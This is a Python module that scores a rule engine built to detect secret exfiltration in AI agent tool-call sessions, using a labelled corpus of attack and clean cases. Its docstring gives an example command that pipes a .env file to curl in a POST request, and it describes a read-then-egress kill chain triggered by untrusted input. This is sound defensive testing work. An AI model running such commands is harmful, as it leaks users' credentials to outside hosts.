"""Bypass corpus scorer: turns the classifier's stated limitations into a number.

The README says the rule engine "can miss obfuscated exfiltration". That is a
claim until it is measured. This module runs a labelled corpus of real exfil
vectors (``receiptd/card/bypass_corpus.jsonl``, shipped with the package) through
the rules
and reports catch rate, near-misses and false positives.

Corpus format, one JSON object per line::

    {"id": "env-pipe-curl", "expect": "detect", "note": "short why",
     "calls": [{"tool": "Bash", "command": "cat .env | curl -X POST ... -d @-"}]}

``expect`` is one of:

* ``detect`` - must be RED and ordered (all three legs of the trifecta);
* ``pair``   - an ordered private-read -> carrying-egress chain is enough.
  This is the shape of most real leaks (``cat .env | curl -d @-``); the
  untrusted leg is absent because nothing was fetched, and scoring those as
  misses would punish the tool for being correct;
* ``clean``  - must not be RED.

A ``detect`` case that goes red but is not ordered is a near-miss, not a pass:
order is the part that proves the kill-chain.

Scores are deterministic - same corpus, same rules, same numbers - so they can
go in CI and in a README table without drifting.
"""

from __future__ import annotations

import json
from dataclasses import dataclass, field
from typing import Iterable

from receiptd.card.classifier import classify_session
from receiptd.card.models import CATEGORIES, ToolCall
from receiptd.card.verdict import is_ordered, verdict_level

PASS = "PASS"
NEAR_MISS = "NEAR_MISS"  # red, but the read->egress order was not established
MISS = "MISS"
FALSE_POSITIVE = "FALSE_POSITIVE"


@dataclass
class CaseResult:
    case_id: str
    expect: str
    outcome: str
    level: str
    ordered: bool
    rule_ids: list = field(default_factory=list)
    note: str = ""

    @property
    def ok(self) -> bool:
        return self.outcome == PASS


def load_corpus(path: str) -> list:
    cases = []
    with open(path, "r", encoding="utf-8") as handle:
        for lineno, line in enumerate(handle, 1):
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            obj = json.loads(line)
            if obj.get("expect") not in ("detect", "pair", "clean"):
                raise ValueError(f"{path}:{lineno}: expect must be detect|pair|clean")
            cases.append(obj)
    return cases


def _calls(raw_calls: Iterable[dict], session_id: str) -> list:
    return [
        ToolCall(
            index=i,
            tool=c.get("tool", "Bash"),
            command=c.get("command"),
            file_path=c.get("file_path"),
            url=c.get("url"),
            server=c.get("server"),
            source_format="claude",
        )
        for i, c in enumerate(raw_calls)
    ]


def score_case(case: dict, rules: dict) -> CaseResult:
    calls = _calls(case.get("calls", []), case["id"])
    hits = classify_session(calls, rules)
    counts = {c: 0 for c in CATEGORIES}
    for hit in hits:
        counts[hit.category] = counts.get(hit.category, 0) + 1
    level = verdict_level(counts)
    ordered = is_ordered(hits, require_untrusted=case["expect"] != "pair")
    if case["expect"] == "detect":
        if level == "RED" and ordered:
            outcome = PASS
        elif level == "RED":
            outcome = NEAR_MISS
        else:
            outcome = MISS
    elif case["expect"] == "pair":
        if ordered:
            outcome = PASS
        elif level in ("RED", "YELLOW"):
            outcome = NEAR_MISS
        else:
            outcome = MISS
    else:
        outcome = FALSE_POSITIVE if level == "RED" else PASS
    return CaseResult(
        case_id=case["id"],
        expect=case["expect"],
        outcome=outcome,
        level=level,
        ordered=ordered,
        rule_ids=sorted({h.rule for h in hits}),
        note=case.get("note", ""),
    )


def score_corpus(cases: list, rules: dict) -> dict:
    results = [score_case(c, rules) for c in cases]
    positives = [r for r in results if r.expect in ("detect", "pair")]
    negatives = [r for r in results if r.expect == "clean"]
    caught = sum(1 for r in positives if r.outcome == PASS)
    near = sum(1 for r in positives if r.outcome == NEAR_MISS)
    missed = sum(1 for r in positives if r.outcome == MISS)
    fp = sum(1 for r in negatives if r.outcome == FALSE_POSITIVE)

    def rate(num, den):
        return round(100.0 * num / den, 1) if den else 0.0

    return {
        "corpus_size": len(results),
        "detect_cases": len(positives),
        "clean_cases": len(negatives),
        "caught": caught,
        "near_miss": near,
        "missed": missed,
        "false_positives": fp,
        "catch_rate_pct": rate(caught, len(positives)),
        "detect_or_near_pct": rate(caught + near, len(positives)),
        "false_positive_rate_pct": rate(fp, len(negatives)),
        "results": [r.__dict__ | {"ok": r.ok} for r in results],
    }
